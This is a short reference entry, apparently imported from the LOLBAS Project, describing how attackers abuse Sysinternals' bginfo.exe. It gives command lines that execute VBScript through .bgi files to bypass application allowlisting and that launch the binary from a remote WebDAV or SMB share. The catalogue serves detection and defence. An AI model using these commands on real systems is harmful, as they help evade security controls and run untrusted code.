---
title: "Bginfo.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# Bginfo.exe

Background Information Utility included with SysInternals Suite

## How attackers use it
- **Execute** (T1218): Execute VBscript code that is referenced within the specified .bgi file.
  `bginfo.exe {PATH:.bgi} /popup /nolicprompt`
- **AWL Bypass** (T1218): Execute VBscript code that is referenced within the specified .bgi file.
  `bginfo.exe {PATH:.bgi} /popup /nolicprompt`
- **Execute** (T1218): Execute bginfo.exe from a WebDAV server.
  `\\10.10.10.10\webdav\bginfo.exe {PATH:.bgi} /popup /nolicprompt`
- **AWL Bypass** (T1218): Execute bginfo.exe from a WebDAV server.
  `\\10.10.10.10\webdav\bginfo.exe {PATH:.bgi} /popup /nolicprompt`
- **Execute** (T1218): This style of execution may not longer work due to patch.
  `\\live.sysinternals.com\Tools\bginfo.exe {PATH_SMB:.bgi} /popup /nolicprompt`
- **AWL Bypass** (T1218): This style of execution may not longer work due to patch.
  `\\live.sysinternals.com\Tools\bginfo.exe {PATH_SMB:.bgi} /popup /nolicprompt`

## Normal locations
- `no default`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
